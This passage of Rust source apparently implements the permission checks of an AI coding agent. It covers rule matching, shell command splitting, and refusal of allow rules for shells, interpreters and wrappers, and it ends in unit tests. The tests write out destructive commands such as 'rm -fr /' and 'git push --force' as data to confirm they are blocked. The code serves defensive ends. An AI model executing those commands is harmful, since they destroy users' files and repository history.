                        || (fold && path_matches(pattern, &absolute.to_lowercase(), None))
                })
        }
        _ => false,
    }
}

/// What `global` and `environment` rules say about a call to `tool` on `target`.
pub fn evaluate(
    global: &[PermissionRule],
    environment: &[PermissionRule],
    tool: &str,
    target: &Target,
) -> Option<RuleAction> {
    match target {
        Target::Command(line) => evaluate_command(global, environment, tool, line),
        _ => decide(global, environment, |rule| rule_matches(rule, tool, target)),
    }
}

/// The strongest action among the matching rules, after environment rules override global
/// rules of equal specificity.
fn decide(
    global: &[PermissionRule],
    environment: &[PermissionRule],
    matches: impl Fn(&PermissionRule) -> bool,
) -> Option<RuleAction> {
    let local: Vec<&PermissionRule> = environment.iter().filter(|rule| matches(rule)).collect();
    let overridden = |rule: &PermissionRule| {
        local
            .iter()
            .any(|own| specificity(own) == specificity(rule))
    };
    local
        .iter()
        .copied()
        .chain(
            global
                .iter()
                .filter(|rule| matches(rule) && !overridden(rule)),
        )
        .map(|rule| rule.action)
        .max()
}

/// How specific a rule is: an exact tool name beats a wildcard, then more literal pattern
/// characters beat fewer.
fn specificity(rule: &PermissionRule) -> (bool, usize) {
    let pattern = rule.pattern.trim();
    (
        !rule.tool.contains('*'),
        pattern.chars().filter(|c| !matches!(c, '*' | '?')).count(),
    )
}

fn patternless(rule: &PermissionRule) -> bool {
    matches!(rule.pattern.trim(), "" | "*" | "**")
}

fn tool_matches(rule: &PermissionRule, tool: &str) -> bool {
    let wanted = rule.tool.trim();
    wanted == "*" || glob(wanted, tool, false)
}

fn rule_matches(rule: &PermissionRule, tool: &str, target: &Target) -> bool {
    if !tool_matches(rule, tool) {
        return false;
    }
    if patternless(rule) {
        return true;
    }
    match target {
        Target::Path { absolute, relative } => {
            path_matches(&rule.pattern, absolute, relative.as_deref())
        }
        Target::Command(line) => prefix_matches(&rule.pattern, &command_words(line)),
        Target::Other => false,
    }
}

fn evaluate_command(
    global: &[PermissionRule],
    environment: &[PermissionRule],
    tool: &str,
    line: &str,
) -> Option<RuleAction> {
    let risky = risky(line);
    let pieces = split_command(line);
    if pieces.is_empty() {
        return decide(global, environment, |rule| {
            tool_matches(rule, tool) && patternless(rule) && over_broad_rule(rule).is_none()
        });
    }
    let mut decisions = Vec::with_capacity(pieces.len());
    for piece in &pieces {
        let words = command_words(piece);
        decisions.push(decide(global, environment, |rule| {
            if !tool_matches(rule, tool) {
                return false;
            }
            // An allow rule that would run any code (`run_command python`, `sudo`, `npx`, or
            // every command) is not applied: the call asks as if the rule were not there.
            if over_broad_rule(rule).is_some() {
                return false;
            }
            if patternless(rule) {
                return true;
            }
            if risky && rule.action == RuleAction::Allow {
                return false;
            }
            prefix_matches(&rule.pattern, &words)
        }));
    }
    if decisions.contains(&Some(RuleAction::Deny)) {
        Some(RuleAction::Deny)
    } else if decisions.contains(&Some(RuleAction::Ask)) {
        Some(RuleAction::Ask)
    } else if decisions.iter().all(|d| *d == Some(RuleAction::Allow)) {
        Some(RuleAction::Allow)
    } else {
        None
    }
}

/// Redirections that only merge or discard output, removed before a line is split.
const HARMLESS_REDIRECTS: &[&str] = &[
    "2>&1",
    "1>&2",
    ">&2",
    ">&1",
    "2>/dev/null",
    ">/dev/null",
    "2> /dev/null",
    "> /dev/null",
    "2>nul",
    ">nul",
    "2>NUL",
    ">NUL",
];

/// `line` with each harmless redirect replaced by a space. A redirect counts only as a whole
/// token: when a file-name character follows it (`>nul.sh`, `>&1out`, `>/dev/null/../x`) it
/// names a file, so it stays in the line for [`risky`] to see.
fn without_harmless_redirects(line: &str) -> String {
    let mut stripped = String::with_capacity(line.len());
    let mut rest = line;
    while let Some(next) = rest.chars().next() {
        let harmless = HARMLESS_REDIRECTS
            .iter()
            .find(|redirect| rest.starts_with(**redirect) && ends_word(&rest[redirect.len()..]));
        if let Some(redirect) = harmless {
            stripped.push(' ');
            rest = &rest[redirect.len()..];
        } else {
            stripped.push(next);
            rest = &rest[next.len_utf8()..];
        }
    }
    stripped
}

/// Whether `after` starts a new word or command (or is empty), rather than continuing a name.
fn ends_word(after: &str) -> bool {
    after
        .chars()
        .next()
        .is_none_or(|next| next.is_whitespace() || matches!(next, ';' | '&' | '|'))
}

/// Whether the line substitutes commands or redirects output into a file. Only a harmless
/// redirect standing as a whole token (`2>&1`, `>/dev/null`, `>nul`) is not counted:
/// `>nul.txt` or `>/dev/null/../x` writes a file and is.
pub fn risky(line: &str) -> bool {
    let line = without_harmless_redirects(line);
    ["`", "$(", "<(", ">("].iter().any(|s| line.contains(s)) || line.contains('>')
}

/// The line's commands, split at `;`, `&&`, `||`, `|`, `&`, and newlines. Quotes are not
/// parsed: a separator inside quotes still splits, which only makes rules stricter. Harmless
/// redirects (as [`risky`] judges them) are removed first.
pub fn split_command(line: &str) -> Vec<String> {
    without_harmless_redirects(line)
        .split([';', '&', '|', '\n', '\r'])
        .map(str::trim)
        .filter(|piece| !piece.is_empty())
        .map(str::to_string)
        .collect()
}

/// A command's words, without leading `NAME=value` assignments; the program is reduced to its
/// file name without `.exe`, `.cmd`, or `.bat` (and lower-cased on Windows), so `/bin/rm` and
/// `RM.EXE` are `rm` there.
fn command_words(command: &str) -> Vec<String> {
    let mut words: Vec<String> = command
        .split_whitespace()
        .skip_while(|word| is_assignment(word))
        .map(str::to_string)
        .collect();
    if let Some(first) = words.first_mut() {
        *first = program_name(first);
    }
    words
}

fn is_assignment(word: &str) -> bool {
    word.split_once('=').is_some_and(|(name, _)| {
        !name.is_empty() && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
    })
}

fn program_name(word: &str) -> String {
    let word = word.trim_matches(|c| c == '"' || c == '\'');
    let name = word.rsplit(['/', '\\']).next().unwrap_or(word);
    let lower = name.to_ascii_lowercase();
    let name = [".exe", ".cmd", ".bat"]
        .iter()
        .find(|suffix| lower.ends_with(*suffix))
        .map_or(name, |suffix| &name[..name.len() - suffix.len()]);
    if cfg!(windows) {
        name.to_ascii_lowercase()
    } else {
        name.to_string()
    }
}

/// Whether `pattern`'s words start `words`. A pattern word may use `*` and `?`; a final `*`
/// word matches the rest of the line, including nothing.
fn prefix_matches(pattern: &str, words: &[String]) -> bool {
    let wanted = command_words(pattern);
    let wanted = match wanted.split_last() {
        Some((last, rest)) if last == "*" => rest,
        _ => wanted.as_slice(),
    };
    if wanted.len() > words.len() {
        return false;
    }
    wanted
        .iter()
        .zip(words)
        .all(|(want, word)| glob(want, word, false))
}

/// The home folder, for `~` in grants and patterns: `HOME`, else `USERPROFILE`, as text; a value
/// that is blank after trimming counts as unset and non-UTF-8 values are ignored. Not the same as
/// the workflow crate's `home_dir`, which returns a path and only treats an empty value as unset.
pub fn home_dir() -> Option<String> {
    ["HOME", "USERPROFILE"]
        .iter()
        .filter_map(|name| std::env::var(name).ok())
        .find(|home| !home.trim().is_empty())
}

/// `path` with a leading `~` replaced by the home folder.
pub fn expand_home(path: &str) -> String {
    let path = path.trim();
    let rest = match path.strip_prefix('~') {
        Some(rest) if rest.is_empty() || rest.starts_with(['/', '\\']) => rest,
        _ => return path.to_string(),
    };
    match home_dir() {
        Some(home) => format!("{}{rest}", home.trim_end_matches(['/', '\\'])),
        None => path.to_string(),
    }
}

fn is_absolute_pattern(pattern: &str) -> bool {
    let bytes = pattern.as_bytes();
    pattern.starts_with('/')
        || (bytes.len() >= 2 && bytes[0].is_ascii_alphabetic() && bytes[1] == b':')
}

/// Whether a path glob matches a file tool's path. A pattern without `/` matches the file name
/// at any depth (`.env`, `*.pem`); an absolute pattern (or one starting with `~`) matches the
/// absolute path; any other pattern matches the path relative to the working directory. `*` and
/// `?` stay within one path segment, `**` crosses segments, and `dir/**` also matches `dir`.
/// Matching ignores case on Windows.
fn path_matches(pattern: &str, absolute: &str, relative: Option<&str>) -> bool {
    let pattern = expand_home(pattern).replace('\\', "/");
    let pattern = pattern.trim().trim_start_matches("./");
    let fold = cfg!(windows);
    let try_match = |text: &str| {
        glob(pattern, text, fold)
            || pattern
                .strip_suffix("/**")
                .is_some_and(|dir| glob(dir, text, fold))
    };
    if !pattern.contains('/') {
        let name = absolute.rsplit('/').next().unwrap_or(absolute);
        return try_match(name);
    }
    if is_absolute_pattern(pattern) {
        return try_match(absolute);
    }
    relative.is_some_and(try_match)
}

/// Glob matching: `**` matches anything, `*` anything but `/`, `?` one character but `/`.
pub fn glob(pattern: &str, text: &str, fold: bool) -> bool {
    let normalize = |s: &str| -> Vec<char> {
        if fold {
            s.chars().flat_map(char::to_lowercase).collect()
        } else {
            s.chars().collect()
        }
    };
    let pattern = normalize(pattern);
    let text = normalize(text);
    // matches[i][j]: pattern[i..] matches text[j..].
    let (p, t) = (pattern.len(), text.len());
    let mut matches = vec![vec![false; t + 1]; p + 1];
    matches[p][t] = true;
    for i in (0..p).rev() {
        let double = pattern[i] == '*' && pattern.get(i + 1) == Some(&'*');
        for j in (0..=t).rev() {
            matches[i][j] = match pattern[i] {
                '*' if double => {
                    // `**` (and a following `/`, so `a/**/b` matches `a/b`) matches any run.
                    let next = if pattern.get(i + 2) == Some(&'/') {
                        i + 3
                    } else {
                        i + 2
                    };
                    matches[i + 2][j]
                        || (next != i + 2 && matches[next][j])
                        || (j < t && matches[i][j + 1])
                }
                '*' => {
                    // The second star of a `**` is handled by the first.
                    if i > 0 && pattern[i - 1] == '*' {
                        matches[i + 1][j]
                    } else {
                        matches[i + 1][j] || (j < t && text[j] != '/' && matches[i][j + 1])
                    }
                }
                '?' => j < t && text[j] != '/' && matches[i + 1][j + 1],
                c => j < t && text[j] == c && matches[i + 1][j + 1],
            };
        }
    }
    matches[0][0]
}

/// The rule "always allow" would add for a call: the program and its subcommand for a simple
/// command line (none for a line with several commands, substitution, or redirection), the
/// file's folder for a file tool, and the whole tool otherwise. No rule is offered for a
/// command whose rule would run any code: an interpreter, a shell, a runner such as `npx` or
/// `cargo run`, or a wrapper such as `env` or `sudo` that runs whatever follows it
/// ([`over_broad_command`]).
pub fn suggest(tool: &str, target: &Target) -> Option<PermissionRule> {
    let pattern = match target {
        Target::Command(line) => {
            if risky(line) || split_command(line).len() != 1 {
                return None;
            }
            // A program word that hides its name (`$SHELL`, `py''thon`) gets no rule, nor one
            // that would run any code.
            let raw = raw_program(line)?;
            if obfuscated(raw, false) || over_broad_command(line).is_some() {
                return None;
            }
            let words = command_words(line);
            let first = words.first()?;
            let mut pattern = first.clone();
            if let Some(second) = words.get(1)
                && second.len() <= 30
                && second
                    .chars()
                    .all(|c| c.is_ascii_alphanumeric() || c == '-' || c == '_' || c == ':')
                && !second.starts_with('-')
            {
                pattern.push(' ');
                pattern.push_str(second);
            }
            if over_broad_command(&pattern).is_some() {
                return None;
            }
            pattern
        }
        Target::Path { absolute, .. } => {
            let folder = absolute.rsplit_once('/').map_or("", |(folder, _)| folder);
            if folder.is_empty() {
                return None;
            }
            format!("{folder}/**")
        }
        Target::Other => String::new(),
    };
    Some(PermissionRule {
        tool: tool.to_string(),
        pattern,
        action: RuleAction::Allow,
    })
}

/// Programs that run whatever command follows them, so a rule naming one allows every command.
const WRAPPERS: &[&str] = &[
    "env", "sudo", "doas", "nohup", "timeout", "nice", "ionice", "xargs", "time", "command",
    "exec", "stdbuf", "setsid", "runas", "watch", "wsl",
];

/// Interpreters and shells: a rule naming one allows any code they are given.
const INTERPRETERS: &[&str] = &[
    "python",
    "python3",
    "python2",
    "pythonw",
    "py",
    "node",
    "deno",
    "bun",
    "bunx",
    "ruby",
    "perl",
    "php",
    "lua",
    "luajit",
    "bash",
    "sh",
    "zsh",
    "fish",
    "dash",
    "ksh",
    "pwsh",
    "powershell",
    "cmd",
    "npx",
    "pnpx",
    "uvx",
    "pipx",
    "java",
    "dotnet",
    "osascript",
    "wscript",
    "cscript",
    "mshta",
];

/// Programs with a subcommand that builds, fetches or starts and runs any program or command:
/// a rule naming the program alone (which covers every subcommand), or with one of these
/// subcommands, allows that. A subcommand that only groups others which run programs
/// (`uv tool run`, `docker compose exec`, `docker container run`) is listed itself, since the
/// rule a suggestion makes stops at the second word.
const RUNNERS: &[(&str, &[&str])] = &[
    ("uv", &["run", "tool"]),
    ("cargo", &["run"]),
    ("go", &["run"]),
    ("docker", &["exec", "run", "compose", "container"]),
    ("podman", &["exec", "run", "compose", "container"]),
    ("nerdctl", &["exec", "run", "compose", "container"]),
    ("kubectl", &["exec", "run"]),
    ("direnv", &["exec"]),
    ("devbox", &["run"]),
    ("mise", &["exec", "x"]),
    ("npm", &["exec", "x"]),
    ("pnpm", &["dlx", "exec"]),
    ("yarn", &["dlx", "exec"]),
    ("bun", &["x"]),
];

/// Whether `name` (a program's name, as [`command_words`] gives it) is an interpreter or a
/// shell, including a versioned Python or Lua such as `python3.12` or `lua5.4`.
fn is_interpreter(name: &str) -> bool {
    let name = name.to_ascii_lowercase();
    let versioned = |base: &str| {
        name.strip_prefix(base).is_some_and(|version| {
            !version.is_empty() && version.chars().all(|c| c.is_ascii_digit() || c == '.')
        })
    };
    INTERPRETERS.contains(&name.as_str()) || versioned("python") || versioned("lua")
}

/// The first word of a command line or pattern as written, after leading `NAME=value`
/// assignments.
fn raw_program(text: &str) -> Option<&str> {
    text.split_whitespace().find(|word| !is_assignment(word))
}

/// Whether a program word as written hides its name: anything but letters, digits and
/// `._+:/-` (and `\` on Windows; `*` and `?` in a rule's pattern), such as `$SHELL`, `py''thon`,
/// `p\ython`, `py^thon` or `pyth[o]n3`. One pair of quotes around the whole word is allowed.
fn obfuscated(word: &str, pattern: bool) -> bool {
    let word = ['"', '\'']
        .iter()
        .find_map(|quote| {
            word.strip_prefix(*quote)
                .and_then(|rest| rest.strip_suffix(*quote))
        })
        .unwrap_or(word);
    word.is_empty()
        || !word.chars().all(|c| {
            c.is_ascii_alphanumeric()
                || matches!(c, '.' | '_' | '+' | ':' | '/' | '-')
                || (c == '\\' && cfg!(windows))
                || (pattern && matches!(c, '*' | '?'))
        })
}

/// The program names a word may stand for: its file name as [`command_words`] reduces it, and
/// the same with escape and quote characters removed (`p\ython` is `python` to a POSIX shell).
fn program_names(word: &str) -> Vec<String> {
    let mut names = vec![program_name(word).to_ascii_lowercase()];
    let bare: String = word
        .chars()
        .filter(|c| !matches!(c, '\\' | '\'' | '"' | '^'))
        .collect();
    let bare = program_name(&bare).to_ascii_lowercase();
    if !names.contains(&bare) {
        names.push(bare);
    }
    names
}

/// Why a `run_command` allow pattern (or a command line, judged as the pattern it would make)
/// would allow arbitrary code, when it would:
///
/// - its program word hides the program's name ([`obfuscated`]);
/// - its first word is a wrapper that runs whatever follows it, so `env python`, `sudo bash`
///   and `timeout 5 sh` are covered too;
/// - an interpreter or a shell;
/// - a runner alone or with its running subcommand (`cargo run`, `docker exec`, `npm exec`).
///
/// A word with `*` or `?` counts when it matches any of those names.
pub fn over_broad_command(pattern: &str) -> Option<String> {
    let raw = raw_program(pattern)?;
    if obfuscated(raw, true) {
        return Some(format!(
            "its program {raw} is quoted, escaped or substituted, so its name cannot be checked"
        ));
    }
    let names = program_names(raw);
    let words = command_words(pattern);
    let second = words.get(1).map(|word| word.to_ascii_lowercase());
    let matches = |name: &str| {
        names.iter().any(|first| {
            if first.contains(['*', '?']) {
                glob(first, name, true)
            } else {
                first == name
            }
        })
    };
    if let Some(wrapper) = WRAPPERS.iter().find(|name| matches(name)) {
        return Some(format!("{wrapper} runs whatever command follows it"));
    }
    if let Some(first) = names.iter().find(|name| is_interpreter(name)) {
        return Some(format!("{first} runs any code it is given"));
    }
    if let Some(interpreter) = INTERPRETERS.iter().find(|name| matches(name)) {
        return Some(format!(
            "{} matches {interpreter}, which runs any code it is given",
            names[0]
        ));
    }
    for (runner, subcommands) in RUNNERS {
        if !matches(runner) {
            continue;
        }
        let runs = match second.as_deref() {
            None => subcommands.first(),
            Some(second) => subcommands.iter().find(|sub| {
                second == **sub || (second.contains(['*', '?']) && glob(second, sub, true))
            }),
        };
        if let Some(sub) = runs {
            return Some(format!(
                "{runner} {sub} builds, fetches or starts and runs any program"
            ));
        }
    }
    None
}

/// How the notice naming saved allow rules that are not applied ([`over_broad_rule`]) begins,
/// so a client can pick it out (the CLI also writes it to standard error).
pub const RULES_NOT_APPLIED: &str =
    "Saved allow rules that would let a command run any code are not applied";

/// Why an allow rule would let a command run any code, when it would: an allow rule for
/// `run_command` (or a wildcard tool covering it) without a pattern (`""`, `*`, `**`: every
/// command), or whose pattern [`over_broad_command`] flags. Such a rule is not applied to
/// commands (the call asks instead; full access is how to run every command unasked), a new one
/// is refused ([`validate_rule`]), and a saved one is kept and named in a one-time notice.
pub fn over_broad_rule(rule: &PermissionRule) -> Option<String> {
    if rule.action != RuleAction::Allow || !tool_matches(rule, COMMAND_TOOL) {
        return None;
    }
    if patternless(rule) {
        return Some(
            "it allows every command; full access mode is how to run commands unasked".into(),
        );
    }
    over_broad_command(&rule.pattern)
}

/// What "Always this session" remembers for a call, as the session's allowance set holds it:
/// the tool's name, except for `run_command`, where it is the exact command line (trimmed) and
/// never the whole tool. `None` for a `run_command` call without a command line: nothing is
/// remembered for it.
pub fn session_allowance(tool: &str, target: &Target) -> Option<String> {
    if tool != COMMAND_TOOL {
        return Some(tool.to_string());
    }
    match target {
        Target::Command(line) if !line.trim().is_empty() => {
            Some(format!("{COMMAND_TOOL} {}", line.trim()))
        }
        _ => None,
    }
}

/// The answer to whether a session's allowances cover a call: see [`session_allows`].
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct SessionCheck {
    /// Whether the call runs without asking.
    pub allowed: bool,
    /// Whether the set holds a tool-wide `run_command` allowance, which is ignored: an
    /// allowance for commands covers one exact command line only.
    pub ignored_tool_wide: bool,
}

/// Whether `allowed` (a session's "Always this session" answers, as [`session_allowance`] keys
/// them) covers a call. A bare `run_command` entry, left by an older daemon or added by mistake,
/// never covers a command: only the exact command line's entry does.
pub fn session_allows(
    allowed: &std::collections::HashSet<String>,
    tool: &str,
    target: &Target,
) -> SessionCheck {
    let ignored_tool_wide = tool == COMMAND_TOOL && allowed.contains(COMMAND_TOOL);
    // A command's key is `run_command <line>`, never the bare tool name.
    let allowed = session_allowance(tool, target).is_some_and(|key| allowed.contains(&key));
    SessionCheck {
        allowed,
        ignored_tool_wide,
    }
}

/// Checks a new rule before it is saved: its shape ([`validate_rule_shape`]), and that it is
/// not an allow rule that would let a command run any code ([`over_broad_rule`]).
pub fn validate_rule(rule: &PermissionRule) -> Result<(), String> {
    validate_rule_shape(rule)?;
    if let Some(why) = over_broad_rule(rule) {
        return Err(format!(
            "an allow rule `{} {}` would let a command run any code ({why}); allow the exact \
             commands you need instead",
            rule.tool.trim(),
            rule.pattern.trim()
        ));
    }
    Ok(())
}

/// Checks a rule's shape only: a tool name and lengths. A rule already saved is sent back with
/// a set that changes something else, so it is checked this way rather than refused again.
pub fn validate_rule_shape(rule: &PermissionRule) -> Result<(), String> {
    let tool = rule.tool.trim();
    if tool.is_empty() {
        return Err("a rule needs a tool name (or * for every tool)".into());
    }
    if tool.chars().any(char::is_whitespace) {
        return Err(format!("{tool:?} is not a tool name"));
    }
    if tool.len() > MAX_RULE_TEXT || rule.pattern.len() > MAX_RULE_TEXT {
        return Err(format!(
            "a rule's tool and pattern are at most {MAX_RULE_TEXT} characters"
        ));
    }
    Ok(())
}

/// Checks a path grant before it is saved: an absolute path, or one starting with `~`.
pub fn validate_grant(grant: &PathGrant) -> Result<(), String> {
    let path = grant.path.trim();
    if path.is_empty() {
        return Err("a path grant needs a path".into());
    }
    let absolute = path == "~"
        || path.starts_with("~/")
        || path.starts_with("~\\")
        || path.starts_with('/')
        || path.starts_with("\\\\")
        || is_absolute_pattern(&path.replace('\\', "/"));
    if !absolute {
        return Err(format!(
            "{path} is not an absolute path (or one starting with ~)"
        ));
    }
    if path.contains(['*', '?']) {
        return Err(format!("{path}: a grant is a path, not a pattern"));
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;
    use imperium_api::PathMode;

    const ASK: Decision = Decision::Ask { sticky: true };
    const ASK_EVERY_TIME: Decision = Decision::Ask { sticky: false };
    const RUN: Decision = Decision::Run;

    #[test]
    fn each_mode_decides_reads_edits_and_commands() {
        use CallKind::{Edit, Execute, Read};
        use PermissionMode::*;
        let table = [
            // mode, read, edit, execute, other that asks, other that does not
            (
                Ask,
                RUN,
                ASK_EVERY_TIME,
                ASK_EVERY_TIME,
                ASK_EVERY_TIME,
                RUN,
            ),
            (Default, RUN, ASK, ASK, ASK, RUN),
            (AcceptEdits, RUN, RUN, ASK, ASK, RUN),
            (
                Plan,
                RUN,
                Decision::Refuse(Refusal::Plan),
                Decision::Refuse(Refusal::Plan),
                Decision::Refuse(Refusal::Plan),
                RUN,
            ),
            (Full, RUN, RUN, RUN, RUN, RUN),
        ];
        for (mode, read, edit, execute, asks, quiet) in table {
            assert_eq!(decide_call(mode, Read, None, false), read, "{mode} read");
            assert_eq!(decide_call(mode, Edit, None, false), edit, "{mode} edit");
            assert_eq!(
                decide_call(mode, Execute, None, false),
                execute,
                "{mode} execute"
            );
            assert_eq!(
                decide_call(mode, CallKind::Other { asks: true }, None, false),
                asks,
                "{mode} other"
            );
            assert_eq!(
                decide_call(mode, CallKind::Other { asks: false }, None, false),
                quiet,
                "{mode} quiet other"
            );
        }
    }

    #[test]
    fn allow_rules_count_except_in_ask_and_plan_modes() {
        use PermissionMode::*;
        let allow = Some(RuleAction::Allow);
        assert_eq!(decide_call(Default, CallKind::Execute, allow, false), RUN);
        assert_eq!(
            decide_call(AcceptEdits, CallKind::Execute, allow, false),
            RUN
        );
        assert_eq!(
            decide_call(Ask, CallKind::Execute, allow, false),
            ASK_EVERY_TIME
        );
        assert_eq!(
            decide_call(Ask, CallKind::Edit, allow, false),
            ASK_EVERY_TIME
        );
        assert_eq!(
            decide_call(Plan, CallKind::Execute, allow, false),
            Decision::Refuse(Refusal::Plan)
        );
        assert_eq!(
            decide_call(Plan, CallKind::Edit, allow, false),
            Decision::Refuse(Refusal::Plan)
        );
        // Ask rules ask every time in every mode, full access included: a session's "always"
        // approval does not lift them.
        let ask = Some(RuleAction::Ask);
        for mode in PermissionMode::ALL {
            assert_eq!(
                decide_call(mode, CallKind::Read, ask, false),
                ASK_EVERY_TIME,
                "{mode}"
            );
            if mode != Plan {
                assert_eq!(
                    decide_call(mode, CallKind::Execute, ask, false),
                    ASK_EVERY_TIME,
                    "{mode}"
                );
            }
        }
        assert_eq!(
            decide_call(Ask, CallKind::Execute, ask, false),
            ASK_EVERY_TIME
        );
    }

    #[test]
    fn deny_rules_and_the_safety_floor_win_in_every_mode() {
        for mode in PermissionMode::ALL {
            for kind in [
                CallKind::Read,
                CallKind::Edit,
                CallKind::Execute,
                CallKind::Other { asks: false },
            ] {
                assert_eq!(
                    decide_call(mode, kind, Some(RuleAction::Deny), false),
                    Decision::Refuse(Refusal::Rule),
                    "{mode} {kind:?}"
                );
            }
            let floored = decide_call(mode, CallKind::Execute, Some(RuleAction::Allow), true);
            if mode == PermissionMode::Plan {
                assert_eq!(floored, Decision::Refuse(Refusal::Plan));
            } else {
                assert_eq!(floored, ASK_EVERY_TIME, "{mode}");
            }
        }
    }

    #[test]
    fn the_safety_floor_covers_destructive_commands_and_secret_files() {
        let floor = |line: &str| safety_floor(CallKind::Execute, &command(line));
        assert!(floor("rm -rf build"));
        assert!(floor("cargo test && rm -fr /"));
        assert!(floor("git push --force origin main"));
        assert!(floor("git reset --hard HEAD~1"));
        assert!(floor("sudo apt install x"));
        assert!(!floor("cargo test"));
        assert!(!floor("git push origin main"));
        assert!(!floor("rm notes.txt"));
        let path = |relative: &str| Target::Path {
            absolute: format!("/p/{relative}"),
            relative: Some(relative.into()),
        };
        assert!(safety_floor(CallKind::Edit, &path(".env")));
        assert!(safety_floor(CallKind::Edit, &path("config/.env.local")));
        assert!(safety_floor(CallKind::Edit, &path(".git/config")));
        assert!(safety_floor(CallKind::Edit, &path("certs/server.pem")));
        // The daemon's record of approved mod permissions, wherever it sits.
        assert!(safety_floor(CallKind::Edit, &path("mod-approvals.json")));
        assert!(safety_floor(
            CallKind::Edit,
            &path("data/imperium/mod-approvals.json")
        ));
        assert!(!safety_floor(CallKind::Read, &path("mod-approvals.json")));
        assert!(!safety_floor(
            CallKind::Edit,
            &path("mod-approvals.json.md")
        ));
        // The encrypted secret file, its key, lock and scratch files.
        for file in [
            "secrets.enc",
            "secrets.key",
            "secrets.lock",
            "secrets.backend",
            "secrets.0a1b2c3d4e5f6071.tmp",
        ] {
            assert!(
                safety_floor(CallKind::Edit, &path(&format!("data/imperium/{file}"))),
                "{file}"
            );
        }
        assert!(!safety_floor(CallKind::Edit, &path("src/secrets.rs")));
        assert!(!safety_floor(CallKind::Edit, &path("src/main.rs")));
        assert!(!safety_floor(CallKind::Read, &path(".env")));
        assert!(!safety_floor(
            CallKind::Edit,
            &path(".github/workflows/ci.yml")
        ));
    }

    #[test]
    fn writes_under_any_git_folder_are_floored_wherever_they_are() {
        // A linked worktree's main repository lies outside the working directory: its hooks
        // are reached by absolute path, with no relative path at all.
        let outside = |absolute: &str| Target::Path {
            absolute: absolute.into(),
            relative: None,
        };
        assert!(safety_floor(
            CallKind::Edit,
            &outside("/home/me/repo/.git/hooks/pre-commit")
        ));
        assert!(safety_floor(
            CallKind::Edit,
            &outside("D:/Git Repositories/repo/.git/worktrees/feature/HEAD")
        ));
        assert!(safety_floor(CallKind::Edit, &outside("/srv/repo/.git")));
        assert!(safety_floor(
            CallKind::Edit,
            &outside("/srv/keys/deploy.pem")
        ));
        assert!(!safety_floor(
            CallKind::Edit,
            &outside("/srv/repo/.gitignore")
        ));
        assert!(!safety_floor(CallKind::Edit, &outside("/srv/repo.git/x")));
    }

    #[test]
    fn the_mode_is_shared_by_clones() {
        let permissions = Permissions::default().with_mode(PermissionMode::Plan);
        let copy = permissions.clone();
        copy.set_mode(PermissionMode::Full);
        assert_eq!(permissions.mode(), PermissionMode::Full);
        assert_eq!(Permissions::default().mode(), PermissionMode::Default);
    }

    fn rule(tool: &str, pattern: &str, action: RuleAction) -> PermissionRule {
        PermissionRule {
            tool: tool.into(),
            pattern: pattern.into(),
            action,
        }
    }

    fn command(line: &str) -> Target {
        Target::Command(line.into())
    }

    fn path(absolute: &str, relative: Option<&str>) -> Target {
        Target::Path {
            absolute: absolute.into(),
            relative: relative.map(str::to_string),
        }
    }

    use RuleAction::{Allow, Ask, Deny};

    #[test]
    fn a_deny_on_an_original_path_covers_the_copy_but_an_allow_does_not_travel() {
        let rules = Permissions::new(
            SharedRules::new(vec![
                rule("read_file", "/orig/secrets/**", Deny),
                rule("read_file", "/orig/ask.txt", Ask),
                rule("read_file", "/orig/open/**", Allow),
                rule("read_file", "/elsewhere/x", Deny),
                rule("read_file", "/orig-other/x", Deny),
            ]),
            SharedRules::default(),
        )
        .with_paths_mirrored(&["/orig"], "/copy");
        let target = |p: &str| path(p, Some("rel"));
        assert_eq!(
            rules.evaluate("read_file", &target("/copy/secrets/key")),
            Some(Deny)
        );
        assert_eq!(
            rules.evaluate("read_file", &target("/copy/ask.txt")),
            Some(Ask)
        );
        assert_eq!(rules.evaluate("read_file", &target("/copy/open/a")), None);
        assert_eq!(rules.evaluate("read_file", &target("/copy/x")), None);
        assert_eq!(rules.evaluate("read_file", &target("/copy-other/x")), None);
        // The original's own rules stand.
        assert_eq!(
            rules.evaluate("read_file", &target("/orig/secrets/key")),
            Some(Deny)
        );
    }

    #[test]
    fn fixed_rules_add_to_the_users_rules_and_never_weaken_them() {
        let path = Target::Path {
            absolute: "/p/secret.txt".into(),
            relative: Some("secret.txt".into()),
        };
        for (tool, pattern) in [
            ("read_file", "secret.txt"),
            ("*", "secret.txt"),
            ("read_file", ""),
        ] {
            // The user's deny stands against a fixed ask of the same specificity.
            let denied = Permissions::new(
                SharedRules::new(vec![rule(tool, pattern, Deny)]),
                SharedRules::default(),
            )
            .with_fixed_rules(vec![rule(tool, pattern, Ask)]);
            assert_eq!(
                denied.evaluate("read_file", &path),
                Some(Deny),
                "{tool} {pattern}"
            );
        }
        // Where the user has no opinion, or only allows, a fixed ask or deny applies.
        let allowed = Permissions::new(
            SharedRules::new(vec![rule("read_file", "", Allow)]),
            SharedRules::default(),
        )
        .with_fixed_rules(vec![rule("read_file", "secret.txt", Ask)]);
        assert_eq!(allowed.evaluate("read_file", &path), Some(Ask));
        let silent = Permissions::default().with_fixed_rules(vec![rule("read_file", "", Deny)]);
        assert_eq!(silent.evaluate("read_file", &path), Some(Deny));
        assert_eq!(silent.evaluate("write_file", &path), None);
        // Commands too.
        let commands = Permissions::new(
            SharedRules::new(vec![rule("run_command", "rm", Deny)]),
            SharedRules::default(),
        )
        .with_fixed_rules(vec![rule("run_command", "rm", Ask)]);
        assert_eq!(
            commands.evaluate("run_command", &command("rm x")),
            Some(Deny)
        );
    }

    #[test]
    fn globs_keep_single_stars_within_a_segment() {
        assert!(glob("*.rs", "main.rs", false));
        assert!(!glob("*.rs", "src/main.rs", false));
        assert!(glob("src/**", "src/a/b.rs", false));
        assert!(glob("src/**/*.rs", "src/main.rs", false));
        assert!(glob("src/**/*.rs", "src/a/b/main.rs", false));
        assert!(!glob("src/**/*.rs", "lib/main.rs", false));
        assert!(glob("a?c", "abc", false));
        assert!(!glob("a?c", "a/c", false));
        assert!(glob("mcp__github__*", "mcp__github__get_issue", false));
        assert!(glob("SRC/*.RS", "src/a.rs", true));
        assert!(!glob("SRC/*.RS", "src/a.rs", false));
    }

    #[test]
    fn command_prefixes_match_whole_words() {
        let rules = [rule(COMMAND_TOOL, "cargo test", Allow)];
        let allowed = |line: &str| evaluate(&rules, &[], COMMAND_TOOL, &command(line));
        assert_eq!(allowed("cargo test"), Some(Allow));
        assert_eq!(allowed("cargo  test -p imperium-tools"), Some(Allow));
